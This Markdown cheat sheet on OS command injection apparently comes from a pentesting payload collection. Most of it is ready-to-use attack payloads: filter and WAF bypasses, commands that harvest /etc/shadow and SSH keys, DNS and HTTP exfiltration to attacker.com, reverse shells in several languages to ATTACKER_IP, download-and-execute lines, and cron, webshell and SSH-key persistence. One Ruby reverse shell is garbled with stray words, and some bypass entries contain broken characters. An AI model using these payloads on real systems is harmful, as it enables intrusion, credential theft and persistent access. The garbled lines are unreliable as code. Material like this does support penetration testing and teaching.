# Command Injection

> Command Injection is a security vulnerability that allows an attacker to execute arbitrary operating system commands on the server that is running the application. This occurs when an application passes unsafe user-supplied data (forms, cookies, HTTP headers) to a system shell. Command injection attacks are possible when an application uses user input to construct system commands without proper input validation or sanitization.

## Summary

* [Tools](#tools)
* [Exploits](#exploits)
  * [Basic Injection Operators](#basic-injection-operators)
  * [Chaining Commands](#chaining-commands)
  * [Inside a Command](#inside-a-command)
* [Blind Injection](#blind-injection)
  * [Time-Based](#time-based)
  * [Out-of-Band (OOB)](#out-of-band-oob)
  * [File-Based](#file-based)
* [Filter Bypass](#filter-bypass)
  * [Bypass Without Spaces](#bypass-without-spaces)
  * [Bypass Blacklisted Commands](#bypass-blacklisted-commands)
  * [Bypass Blacklisted Characters](#bypass-blacklisted-characters)
  * [Bypass Using Encoding](#bypass-using-encoding)
  * [Bypass Using Variables](#bypass-using-variables)
  * [Bypass Length Restrictions](#bypass-length-restrictions)
* [OS-Specific Payloads](#os-specific-payloads)
  * [Linux](#linux)
  * [Windows](#windows)
* [Injection in Different Contexts](#injection-in-different-contexts)
  * [PHP](#php)
  * [Python](#python)
  * [Java](#java)
  * [Node.js](#nodejs)
  * [Ruby](#ruby)
* [Reverse Shells](#reverse-shells)
  * [Bash](#bash)
  * [Python](#python-reverse-shell)
  * [Perl](#perl)
  * [PHP](#php-reverse-shell)
  * [Ruby](#ruby-reverse-shell)
  * [Netcat](#netcat)
  * [PowerShell](#powershell)
* [Data Exfiltration](#data-exfiltration)
* [Chained Exploitation](#chained-exploitation)
* [WAF Bypass Techniques](#waf-bypass-techniques)
* [Labs](#labs)
* [References](#references)

## Tools

* [commixproject/commix](https://github.com/commixproject/commix) - Automated All-in-One OS command injection exploitation tool
* [projectdiscovery/interactsh](https://github.com/projectdiscovery/interactsh) - Out-of-band interaction gathering server and client library
* [Burp Collaborator](https://portswigger.net/burp/documentation/collaborator) - For OOB testing within Burp Suite

## Exploits

### Basic Injection Operators

Command injection relies on metacharacters that the shell interprets as command separators or command substitution operators.

| Operator | Description | Example |
|----------|-------------|---------|
| `;` | Command separator (Unix) | `; ls` |
| `\|` | Pipe, passes output | `\| ls` |
| `&&` | AND, executes if first succeeds | `&& ls` |
| `\|\|` | OR, executes if first fails | `\|\| ls` |
| `` ` `` | Backtick substitution | `` `ls` `` |
| `$()` | Command substitution | `$(ls)` |
| `\n` | Newline (URL: `%0a`) | `%0als` |
| `\r` | Carriage return (URL: `%0d`) | `%0dls` |
| `&` | Background execution | `& ls` |

### Chaining Commands

```bash
# Sequential execution
original_cmd; injected_cmd

# AND operator — injected_cmd runs only if original succeeds
original_cmd && injected_cmd

# OR operator — injected_cmd runs only if original fails
original_cmd || injected_cmd

# Pipe — feed output of original into injected
original_cmd | injected_cmd

# Background the original, then run injected
original_cmd & injected_cmd

# Newline-based injection
original_cmd%0ainjected_cmd
original_cmd%0d%0ainjected_cmd
```

### Inside a Command

When injection point is within a string passed to a command:

```bash
# If input goes into: ping -c 1 <INPUT>
127.0.0.1; whoami
127.0.0.1 | whoami
`whoami`.attacker.com
$(whoami).attacker.com

# If input is quoted: curl "http://<INPUT>"
"; whoami; #
$(whoami).attacker.com"
`whoami`.attacker.com"

# If input is in a filename: cat /path/<INPUT>
../../../etc/passwd
file.txt; whoami
file.txt$(whoami)
```

## Blind Injection

When command output is not reflected in the response.

### Time-Based

```bash
# Linux
; sleep 10
| sleep 10
&& sleep 10
|| sleep 10
`sleep 10`
$(sleep 10)

# Ping-based (counts ICMP packets)
; ping -c 10 127.0.0.1
| ping -c 10 127.0.0.1

# Windows
& ping -n 10 127.0.0.1
&& timeout /t 10
| ping -n 10 127.0.0.1

# Conditional time-based (extract data bit by bit)
; if [ $(whoami | cut -c 1) = "r" ]; then sleep 5; fi
; ping -c $(cat /etc/passwd | wc -l) 127.0.0.1
```

### Out-of-Band (OOB)

Exfiltrate data via DNS or HTTP callbacks.

```bash
# DNS-based exfiltration
; nslookup $(whoami).attacker.com
; dig $(whoami).attacker.com
; host $(whoami).attacker.com
| nslookup `whoami`.attacker.com
; ping -c 1 $(whoami).attacker.com

# HTTP-based exfiltration
; curl http://attacker.com/$(whoami)
; wget http://attacker.com/$(id|base64)
; curl http://attacker.com/ -d @/etc/passwd
; wget --post-file=/etc/passwd http://attacker.com/

# Multi-line exfiltration via DNS (line by line)
; for line in $(cat /etc/passwd | base64 -w 60); do nslookup $line.attacker.com; done

# Windows OOB
& nslookup %USERNAME%.attacker.com
& curl http://attacker.com/%USERNAME%
& powershell -c "Invoke-WebRequest http://attacker.com/$env:USERNAME"
& certutil -urlcache -split -f http://attacker.com/%COMPUTERNAME%
```

### File-Based

Write output to a web-accessible directory.

```bash
# Write to web root
; whoami > /var/www/html/output.txt
; ls -la / > /var/www/html/output.txt

# Write to temp and retrieve
; cat /etc/passwd > /tmp/output.txt
```

## Filter Bypass

### Bypass Without Spaces

```bash
# Using $IFS (Internal Field Separator, defaults to space/tab/newline)
;cat$IFS/etc/passwd
;cat${IFS}/etc/passwd
;cat$IFS$9/etc/passwd

# Using tab (%09)
;cat%09/etc/passwd

# Using brace expansion
{cat,/etc/passwd}
{ls,-la,/}

# Using input redirection
cat</etc/passwd

# Using $'\x20' (space in hex)
;cat$'\x20'/etc/passwd

# Windows
type%09C:\Windows\win.ini
dir%09C:\
cmd/c"whoami"
```

### Bypass Blacklisted Commands

```bash
# Single quotes (breaking up the command)
w'h'o'am'i
c'a't /etc/passwd
who$@ami

# Double quotes
w"h"o"am"i
c"a"t /etc/passwd

# Backslash
w\h\o\a\m\i
c\a\t /etc/passwd
/e\tc/pa\ss\wd

# Wildcards and glob patterns
/bin/c?t /etc/passwd
/bin/ca* /etc/passwd
/???/??t /???/??????
/???/??t /???/??ss??

# Using variables
a=c;b=at;$a$b /etc/passwd
a=who;b=ami;$a$b

# Using printf
$(printf '\x63\x61\x74') /etc/passwd
$(printf '\143\141\164') /etc/passwd

# Using xxd / rev
echo 'tac' | rev
echo '636174' | xxd -r -p

# Using PATH
# If 'cat' is blocked, use alternatives:
tac /etc/passwd
nl /etc/passwd
head /etc/passwd
tail /etc/passwd
less /etc/passwd
more /etc/passwd
sort /etc/passwd
uniq /etc/passwd
strings /etc/passwd
od -A x -t x1z /etc/passwd
xxd /etc/passwd
base64 /etc/passwd | base64 -d
rev /etc/passwd | rev
paste /etc/passwd
fold /etc/passwd
dd if=/etc/passwd
cp /etc/passwd /dev/stdout
```

### Bypass Blacklisted Characters

```bash
# Bypass semicolon (;)
%0a (newline)
%0d%0a (CRLF)
&&
||
|

# Bypass pipe (|)
; command
&& command
%0a command

# Bypass ampersand (&)
; command
%0a command
%26 (URL encoded)

# Bypass slash (/)
${HOME:0:1}  # extracts '/' from $HOME=/root
$(echo L2V0Yy9wYXNzd2Q= | base64 -d)  # /etc/passwd in base64
${PATH%%:*}  # first entry from PATH, often starts with /

# Bypass dash (-)
# use options as separate arguments
cat ${HOME:0:1}etc${HOME:0:1}passwd
```

### Bypass Using Encoding

```bash
# Base64
echo Y2F0IC9ldGMvcGFzc3dk | base64 -d | bash
bash<<<$(echo Y2F0IC9ldGMvcGFzc3dk|base64 -d)
echo Y2F0IC9ldGMvcGFzc3dk | base64 -d | sh

# Hex
echo 636174202f6574632f706173737764 | xxd -r -p | bash
python3 -c "import os;os.system(bytes.fromhex('636174202f6574632f706173737764').decode())"

# Octal
$'\143\141\164' $'\057\145\164\143\057\160\141\163\163\167\144'

# URL encoding (double encoding)
%253B (double-encoded ;)
%25%37%63 (double-encoded |)

# Unicode normalization
＄(whoami)  # fullwidth dollar sign
```

### Bypass Using Variables

```bash
# Environment variable manipulation
X=$'cat\x20/etc/passwd'&&$X
CMD=$'\x63\x61\x74\x20\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64'&&$CMD

# Variable assignment in injection
a]a]a;{echo,Y2F0IC9ldGMvcGFzc3dk}|{base64,-d}|bash

# IFS manipulation
IFS=,;`cat<<<cat,/etc/passwd`

# Empty variable bypass
c${not_exist}at /etc/passwd
c${x}at /etc/passwd
cat$u /etc/passwd
```

### Bypass Length Restrictions

```bash
# Writing commands byte-by-byte
>dir
echo c>a
echo a>>a
echo t>>a
echo ' '>>a
echo />>a
echo e>>a
echo t>>a
echo c>>a
echo />>a
echo p>>a
echo a>>a
echo s>>a
echo s>>a
echo w>>a
echo d>>a
sh a

# Using wget to fetch a payload
;wget attacker.com/s -O /tmp/s;sh /tmp/s
;curl attacker.com/s|sh
```

## OS-Specific Payloads

### Linux

```bash
# System information
; uname -a
; cat /etc/os-release
; cat /proc/version
; hostname
; id
; whoami

# Network information
; ifconfig
; ip addr
; cat /etc/hosts
; cat /etc/resolv.conf
; netstat -an
; ss -tlnp

# File system enumeration
; ls -la /
; find / -perm -4000 2>/dev/null  # SUID binaries
; cat /etc/crontab
; ls -la /etc/cron*

# Credential harvesting
; cat /etc/passwd
; cat /etc/shadow
; cat ~/.bash_history
; cat ~/.ssh/id_rsa
; cat /home/*/.ssh/id_rsa
; env | grep -i pass
; find / -name "*.conf" -exec grep -l "password" {} \; 2>/dev/null
```

### Windows

```cmd
:: System information
& systeminfo
& hostname
& whoami /all
& net user
& net localgroup administrators

:: Network
& ipconfig /all
& netstat -an
& arp -a
& route print
& net share

:: File system
& dir C:\Users
& type C:\Windows\win.ini
& dir /s /b C:\*.txt
& findstr /si "password" C:\*.txt C:\*.ini C:\*.xml

:: Credential harvesting
& type C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
& reg query HKLM /f password /t REG_SZ /s
& cmdkey /list
& dir C:\Users\*\.ssh\id_rsa
```

## Injection in Different Contexts

### PHP

```php
// Vulnerable functions
system($input);
exec($input, $output);
shell_exec($input);
passthru($input);
popen($input, 'r');
proc_open($input, ...);
pcntl_exec($input);
`$input`;  // backtick operator

// Example vulnerable code
$ip = $_GET['ip'];
system("ping -c 4 " . $ip);

// Payload: ?ip=127.0.0.1;whoami
// Payload: ?ip=127.0.0.1|whoami
// Payload: ?ip=$(whoami)
```

### Python

```python
# Vulnerable functions
os.system(input)
os.popen(input)
subprocess.call(input, shell=True)
subprocess.Popen(input, shell=True)
subprocess.run(input, shell=True)
commands.getstatusoutput(input)  # Python 2

# Example vulnerable code
import os
domain = request.args.get('domain')
os.system("nslookup " + domain)

# Payload: ?domain=example.com;whoami
```

### Java

```java
// Vulnerable constructs
Runtime.getRuntime().exec(input);
ProcessBuilder pb = new ProcessBuilder(input);
// Note: Runtime.exec() does NOT invoke a shell by default
// To get shell injection, the app must explicitly use:
Runtime.getRuntime().exec(new String[]{"/bin/sh", "-c", input});
Runtime.getRuntime().exec("cmd /c " + input);  // Windows

// ProcessBuilder with shell
new ProcessBuilder("/bin/sh", "-c", input).start();
```

### Node.js

```javascript
// Vulnerable functions
child_process.exec(input);         // uses shell
child_process.execSync(input);     // uses shell, synchronous
child_process.spawn(cmd, {shell: true});

// Example
const { exec } = require('child_process');
app.get('/lookup', (req, res) => {
  exec('nslookup ' + req.query.domain, (err, stdout) => {
    res.send(stdout);
  });
});

// Payload: ?domain=example.com;whoami
```

### Ruby

```ruby
# Vulnerable constructs
system(input)
exec(input)
`#{input}`
%x(#{input})
IO.popen(input)
Open3.capture2(input)
Kernel.open("| #{input}")  # pipe prefix triggers command execution

# Example
domain = params[:domain]
output = `nslookup #{domain}`
```

## Reverse Shells

### Bash

```bash
bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1
bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1'
0<&196;exec 196<>/dev/tcp/ATTACKER_IP/PORT; sh <&196 >&196 2>&196
exec 5<>/dev/tcp/ATTACKER_IP/PORT;cat <&5 | while read line; do $line 2>&5 >&5; done
```

### Python Reverse Shell

```bash
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKER_IP",PORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("ATTACKER_IP",PORT));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("/bin/sh")'
```

### Perl

```bash
perl -e 'use Socket;$i="ATTACKER_IP";$p=PORT;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'

perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,"ATTACKER_IP:PORT");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'
```

### PHP Reverse Shell

```bash
php -r '$sock=fsockopen("ATTACKER_IP",PORT);exec("/bin/sh -i <&3 >&3 2>&3");'
php -r '$sock=fsockopen("ATTACKER_IP",PORT);$proc=proc_open("/bin/sh -i",array(0=>$sock,1=>$sock,2=>$sock),$pipes);'
```

### Ruby Reverse Shell

```bash
ruby -rsocket -e 'f=TCPSocket.open("ATTACKER_IP",PORT).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
ruby -rsocket -e 'exit if fork;c=TCPSocket.new("ATTACKER_IP",PORT);loop{c.gets.chomp!;(exit! if $_=="exit");($_=~/444444/telerik)?(IO.popen(googletag,$_telerik,"r"){|io|c.print io.read}):((determine system($_))rescue c.puts "failed: #{$!}")}'
```

### Netcat

```bash
nc -e /bin/sh ATTACKER_IP PORT
nc -e cmd.exe ATTACKER_IP PORT
ncat ATTACKER_IP PORT -e /bin/sh

# Without -e flag (OpenBSD nc)
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ATTACKER_IP PORT >/tmp/f
```

### PowerShell

```powershell
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKER_IP',PORT);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"

# Base64 encoded version for evasion
powershell -enc <base64_encoded_payload>

# Shorter variant
$sm=(New-Object Net.Sockets.TCPClient("ATTACKER_IP",PORT)).GetStream();[byte[]]$bt=0..65535|%{0};while(($i=$sm.Read($bt,0,$bt.Length)) -ne 0){;$d=(New-Object Text.ASCIIEncoding).GetString($bt,0,$i);$st=([text.encoding]::ASCII).GetBytes((iex $d 2>&1));$sm.Write($st,0,$st.Length)}
```

## Data Exfiltration

```bash
# Via DNS (limited to 63 chars per label, 253 total)
; x=$(cat /etc/passwd | base64 -w 0 | cut -c1-60); nslookup $x.attacker.com

# Via HTTP POST
; curl -X POST -d "$(cat /etc/passwd)" http://attacker.com/exfil
; wget --post-data="$(cat /etc/shadow)" http://attacker.com/exfil

# Via ICMP
; cat /etc/passwd | xxd -p -c 16 | while read line; do ping -c 1 -p $line attacker.com; done

# Via file upload
; curl -F "file=@/etc/passwd" http://attacker.com/upload

# Compress and exfiltrate
; tar czf - /etc/ | base64 | curl -d @- http://attacker.com/exfil
; tar czf /tmp/data.tar.gz /etc/passwd /etc/shadow; curl -F "f=@/tmp/data.tar.gz" http://attacker.com/

# Windows exfiltration
& powershell -c "Invoke-WebRequest -Uri http://attacker.com/ -Method POST -Body (Get-Content C:\Users\Admin\Desktop\secrets.txt)"
& certutil -encode C:\secrets.txt C:\encoded.txt & type C:\encoded.txt
```

## Chained Exploitation

```bash
# Command injection → File write → Webshell
; echo '<?php system($_GET["cmd"]); ?>' > /var/www/html/shell.php

# Command injection → Cron persistence
; echo '* * * * * root bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1' >> /etc/crontab

# Command injection → SSH key persistence
; mkdir -p ~/.ssh; echo 'ssh-rsa AAAA...' >> ~/.ssh/authorized_keys

# Command injection → Download & execute
; curl http://attacker.com/payload.sh | bash
; wget http://attacker.com/payload.sh -O /tmp/p.sh && chmod +x /tmp/p.sh && /tmp/p.sh

# Command injection → Container escape (if in Docker)
; cat /proc/1/cgroup  # check if containerized
; mount | grep docker
; fdisk -l  # check for host disk access
```

## WAF Bypass Techniques

```bash
# Double encoding
%253B  →  ;  (after double decode)
%25%37%63  →  |

# Case variation (Windows)
WhOaMi
CMD /C "whoami"

# Unicode / fullwidth characters
＄(whoami)  # U+FF04 fullwidth dollar sign
；ls         # U+FF1B fullwidth semicolon

# Parameter pollution
?ip=127.0.0.1&ip=;whoami  # second param may bypass WAF

# HTTP parameter fragments
?ip=127.0.0.1%0a&cmd=whoami  # split across params

# Using uncommon command variants
/usr/bin/w]hoam]i  →  use full path
busybox whoami  →  use busybox builtins

# Request smuggling to bypass WAF
# Transfer-Encoding: chunked with malformed chunk sizes

# Null bytes (%00)
;whoami%00.jpg  # may bypass extension checks
;whoami%00      # may truncate string in some languages

# Wildcard based
/b?n/c?t /e?c/p?ss?d
```

## Labs

* [PortSwigger - OS command injection, simple case](https://portswigger.net/web-security/os-command-injection/lab-simple)
* [PortSwigger - Blind OS command injection with time delays](https://portswigger.net/web-security/os-command-injection/lab-blind-time-delays)
* [PortSwigger - Blind OS command injection with output redirection](https://portswigger.net/web-security/os-command-injection/lab-blind-output-redirection)
* [PortSwigger - Blind OS command injection with OOB interaction](https://portswigger.net/web-security/os-command-injection/lab-blind-out-of-band)
* [PortSwigger - Blind OS command injection with OOB data exfiltration](https://portswigger.net/web-security/os-command-injection/lab-blind-out-of-band-data-exfiltration)
* [PentesterLab - Command Injection](https://pentesterlab.com/exercises/command_injection)
* [HackTheBox - Command Injection Challenges](https://www.hackthebox.com/)

## References

* [OWASP - Command Injection](https://owasp.org/www-community/attacks/Command_Injection)
* [OWASP - OS Command Injection Defense Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html)
* [PayloadsAllTheThings - Command Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection)
* [HackTricks - Command Injection](https://book.hacktricks.xyz/pentesting-web/command-injection)
* [PortSwigger - OS command injection](https://portswigger.net/web-security/os-command-injection)
* [CWE-78: Improper Neutralization of Special Elements used in an OS Command](https://cwe.mitre.org/data/definitions/78.html)
